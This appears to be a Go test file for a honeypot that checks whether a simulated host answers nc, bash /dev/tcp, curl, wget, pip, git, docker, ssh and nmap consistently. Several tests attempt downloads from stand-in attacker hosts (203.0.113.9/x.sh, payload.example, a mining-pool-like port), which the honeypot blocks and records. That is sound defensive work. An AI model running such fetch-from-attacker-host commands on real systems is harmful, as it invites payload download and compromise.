package sys

import (
	"fmt"
	"strings"
	"sync"
	"testing"

	"github.com/the-it-dept/honeypot/internal/event"
	"github.com/the-it-dept/honeypot/internal/world"
)

// Whatever program asks, an address and a port have one answer.
func TestEveryToolFindsTheSame(t *testing.T) {
	b := newSeat(t)
	peers := world.Peers(b.d.Machine)
	node, head, bastion := peers[0].IP, peers[7].IP, peers[5].IP
	_, share := world.StorageNet(b.d.Machine)
	for _, x := range []struct {
		host  string
		port  int
		state string
	}{{node.String(), 22, "open"}, {head.String(), 22, "open"}, {head.String(), 6443, "open"}, {bastion.String(), 3128, "open"}, {share.String(), 2049, "open"},
		{node.String(), 6443, "refused"}, {node.String(), 23, "refused"}, {b.d.Machine.Gateway.String(), 22, "open"}, {b.d.Machine.Gateway.String(), 23, "refused"}, {"localhost", 9100, "open"}, {"localhost", 9101, "refused"}, {"203.0.113.9", 443, "silent"}, {"github.com", 443, "open"}, {"github.com", 22, "open"}, {"raw.githubusercontent.com", 443, "open"}, {"github.com", 9418, "silent"}, {"rvn-eu.example.org", 3333, "open"}, {"rvn-eu.example.org", 3306, "refused"}, {"1.1.1.1", 53, "open"}, {"1.1.1.1", 81, "silent"}} {
		said := map[string]string{"open": "", "refused": "Connection refused", "silent": "onnection timed out"}[x.state]
		var all sync.WaitGroup // each waits as long as a person would
		for tool, line := range map[string]string{
			"nc":      fmt.Sprintf("nc -zv %s %d", x.host, x.port),
			"bash":    fmt.Sprintf("bash -c 'exec 3<>/dev/tcp/%s/%d && echo succeeded'", x.host, x.port),
			"python":  fmt.Sprintf("python3 -c 'import socket; s=socket.socket(); s.connect((\"%s\",%d)); print(\"succeeded\")'", x.host, x.port),
			"telnet":  fmt.Sprintf("telnet %s %d </dev/null | grep -q Connected && echo succeeded", x.host, x.port),
			"wget":    fmt.Sprintf("wget -t1 -T2 -O- http://%s:%d/", x.host, x.port),
			"curl":    fmt.Sprintf("curl -sv -m 2 http://%s:%d/", x.host, x.port),
			"openssl": fmt.Sprintf("openssl s_client -connect %s:%d </dev/null", x.host, x.port),
		} {
			all.Go(func() {
				got := b.run("(" + line + ") 2>&1")
				web := tool == "wget" || tool == "curl" || tool == "openssl"
				switch {
				case said != "" && !strings.Contains(got, said):
					t.Errorf("%s: %s: no %q in %s", tool, line, said, got)
				case said == "" && (strings.Contains(got, "refused") || strings.Contains(got, "No route") || strings.Contains(got, "timed out") || !web && !strings.Contains(got, "succeeded")):
					t.Errorf("%s: %s: it is open, and says %s", tool, line, got)
				}
			})
		}
		all.Wait()
	}
	b.has("ssh -o BatchMode=yes -o StrictHostKeyChecking=no "+node.String()+" id 2>&1", "Permission denied (publickey,password)")
	b.has("ssh -o BatchMode=yes -p 23 "+node.String()+" id 2>&1", "port 23: Connection refused")
	b.has("echo x | nc -w1 "+node.String()+" 22", "SSH-2.0-OpenSSH_9.6p1 Ubuntu", "Invalid SSH identification string.")
	banner := world.SignOf(b.d.Machine).Rule // ssh shows it unless it is to be quiet
	b.has("ssh -o BatchMode=yes -o StrictHostKeyChecking=no "+node.String()+" id 2>&1", banner)
	for _, o := range []string{"-q", "-o LogLevel=ERROR", "-oLogLevel=quiet"} {
		if out := b.run("ssh -o BatchMode=yes -o StrictHostKeyChecking=no " + o + " " + node.String() + " id 2>&1"); strings.Contains(out, banner) || !strings.Contains(out, "Permission denied") {
			t.Errorf("ssh %s says %s", o, out)
		}
	}
	b.has("rsync -a -e 'ssh -o StrictHostKeyChecking=no' /etc/hosts root@"+node.String()+":/tmp/ 2>&1", "Permission denied (publickey,password)", "code 255")
	b.has("rsync /etc/hosts rsync://"+node.String()+"/x/ 2>&1", "Connection refused (111)", "code 10")
	b.has("python3 -c 'import urllib.request; urllib.request.urlopen(\"http://203.0.113.9/\")' 2>&1", "[Errno 110] Connection timed out")
	b.has("git clone git@github.com:a/b.git 2>&1", "git@github.com: Permission denied (publickey).", "Could not read from remote repository")
}

// The server that kubectl's configuration names is there for curl as well, and is the same cluster.
func TestTheControlPlaneAnswers(t *testing.T) {
	b := newSeat(t)
	head := world.Peers(b.d.Machine)[7].IP
	b.has(fmt.Sprintf("curl -sk https://%s:6443/version", head), `"gitVersion": "v1.34`)
	b.has(fmt.Sprintf("openssl s_client -connect %s:6443 </dev/null 2>&1", head), "CONNECTED(00000003)", "depth=", "Certificate chain", "-----BEGIN CERTIFICATE-----", "New, TLSv1.3", "DONE")
}

// Packages come through the proxy on the bastion, as the files say, and it lets nothing else out.
func TestPackagesComeThroughTheProxy(t *testing.T) {
	b := newSeat(t)
	proxy := world.Proxy(b.d.Machine)
	b.has("cat /etc/pip.conf /etc/apt/apt.conf.d/95proxy /etc/gitconfig /etc/npmrc /etc/docker/daemon.json", "proxy = "+proxy, "Acquire::http::Proxy \""+proxy, "https-proxy="+proxy, "\"https-proxy\": \""+proxy)
	b.has("git config --system http.proxy; pip config list; apt-config dump | grep Proxy", proxy+"\nglobal.proxy='"+proxy+"'\nAcquire::http::Proxy \""+proxy+"\";")
	b.has("curl -sSI -x "+proxy+" https://pypi.org/simple/ 2>&1; echo $?", "HTTP/2 200", "\n0")
	b.has("curl -sS -x "+proxy+" https://payload.example/x 2>&1; echo $?", "curl: (56) CONNECT tunnel failed, response 403\n56")
	b.has("export https_proxy="+proxy+" http_proxy="+proxy+"; wget -O- https://payload.example/ 2>&1; curl -si http://payload.example/", "Proxy tunneling failed: Forbidden", "HTTP/1.1 403 Forbidden", "X-Squid-Error: ERR_ACCESS_DENIED 0")
	b.has("http_proxy="+proxy+" curl -s localhost:9100/ -o /dev/null -w '%{http_code}\n'", "403")
	b.has("http_proxy="+proxy+" no_proxy=localhost curl -s localhost:9100/ -o /dev/null -w '%{http_code}\n'", "200")
}

// Nothing leaves this process, and still there is one world outside: the hosts that everybody builds from answer all that
// asks for them, and everything else is as silent for one program as for the next. Where it wanted to go is kept.
func TestTheWorldOutsideIsOne(t *testing.T) {
	b := newSeat(t)
	b.has("curl -sI https://github.com/", "HTTP/", "200", "server: github.com", "x-github-request-id: ")
	b.has("curl -s -o /dev/null -w '%{http_code} ' https://github.com -o /dev/null https://pypi.org/simple/requests/ -o /dev/null http://archive.ubuntu.com/ubuntu/dists/noble/InRelease -o /dev/null https://huggingface.co/", "200 200 200 200")
	b.has("wget -q --spider https://pypi.org/ && echo there", "there")
	b.has("ping -c2 -W1 github.com", "2 packets transmitted, 2 received, 0% packet loss")
	b.has("ping -c2 -W1 203.0.113.9; echo $?", "2 packets transmitted, 0 received, 100% packet loss", "\n1")
	b.has("traceroute -n -m 9 203.0.113.9", " 9  * * *")
	b.has("traceroute -n github.com", " ms\n")
	b.has("curl -sS http://203.0.113.9/x.sh 2>&1; echo $?", "curl: (28) Failed to connect to 203.0.113.9 port 80 after ", " ms: Couldn't connect to server\n28")
	b.has("curl -sSL https://github.com/a/b/releases/download/v1/c.tar.gz -m 2 -w '%{http_code}' 2>&1", "ServerBusy", "503") // what is there nobody here has
	b.has("git ls-remote https://github.com/a/b 2>&1", "HEAD")
	b.has("git clone https://payload.example/a/b 2>&1", "fatal: unable to access 'https://payload.example/a/b/': CONNECT tunnel failed, response 403")
	b.has("git clone http://203.0.113.9/b 2>&1", "The requested URL returned error: 503")
	b.has("git clone git://203.0.113.9/b 2>&1", "fatal: unable to connect to 203.0.113.9:\n203.0.113.9[0: 203.0.113.9]: errno=Connection timed out")
	b.has("git clone https://pypi.org/b 2>&1", "repository 'https://pypi.org/b/' not found")
	b.has("pip install --break-system-packages --retries 1 -i https://payload.example/simple foo 2>&1; echo $?", "Looking in indexes: https://payload.example/simple\nWARNING: Retrying (Retry(total=0,", "OSError('Tunnel connection failed: 403 Forbidden'))': /simple/foo/", "from versions: none", "\n1")
	b.has("pip install --break-system-packages http://203.0.113.9/x.tar.gz 2>&1", "  ERROR: HTTP error 503 while getting http://203.0.113.9/x.tar.gz\n")
	b.has("pip install --break-system-packages foo 2>&1", "Successfully installed foo-")
	b.has("docker pull payload.example/a/b 2>&1; echo $?", "Error response from daemon: Get \"https://payload.example/v2/\": Forbidden\n1")
	b.has("docker run 203.0.113.9:5000/x 2>&1; echo $?", "docker: Error response from daemon: Get \"https://203.0.113.9:5000/v2/\": Service Unavailable", "\n125")
	b.has("docker pull ghcr.io/a/b 2>&1", "Status: Downloaded newer image for ghcr.io/a/b:latest")
	got := ""
	for _, e := range append(b.events(Connect), b.events(event.Download)...) {
		got += e.Host + e.URL + " "
	}
	for _, want := range []string{"203.0.113.9 ", "http://203.0.113.9/x.sh", "https://payload.example/a/b", "http://203.0.113.9/x.tar.gz", "payload.example ", "docker://payload.example/a/b", "docker://203.0.113.9:5000/x"} {
		if !strings.Contains(got, want) {
			t.Errorf("not recorded: %s in %s", want, got)
		}
	}
}

// Wget tries again and again where nothing answers, which is one thing to know; busybox's gives up at once.
func TestTriesAreOneAttempt(t *testing.T) {
	b := newSeat(t)
	b.has("wget -T 1 -t 2 http://198.51.100.99/w.sh", "failed: Connection timed out.\nRetrying.\n", "(try: 2)", "Giving up.")
	if got := b.run("busybox wget http://198.51.100.98/w.sh 2>&1"); strings.Count(got, "Connection timed out") != 1 {
		t.Errorf("%q", got)
	}
	if l := b.events(event.Download); len(l) != 2 || l[0].Host != "198.51.100.99" || l[1].Host != "198.51.100.98" {
		t.Errorf("%+v", l)
	}
}

// A scan of the neighbours lists the ports that the other tools get through to.
func TestNmapFindsTheNeighbours(t *testing.T) {
	b := newSeat(t)
	m := b.d.Machine
	peers := world.Peers(m)
	b.has("nmap -p 22,6443 "+peers[7].IP.String(), "Host is up", "22/tcp   open  ssh\n", "6443/tcp open", "MAC Address: "+strings.ToUpper(peers[7].MAC), "(1 host up)")
	b.has("nmap -sn "+m.Gateway.String(), "Host is up", "(Arista Networks)", "(1 host up)")
	net := fmt.Sprintf("%s/22", m.PrivateIP)
	b.has("nmap -sn "+net, "("+m.Gateway.String()+")", "("+peers[0].IP.String()+")", "("+m.PrivateIP.String()+")")
	b.has("nmap "+net+" | grep -A9 '("+peers[5].IP.String()+")'", "3128/tcp open  squid-http")
	b.has("nmap 127.0.0.1", "22/tcp   open  ssh\n", "(1 host up)")
}
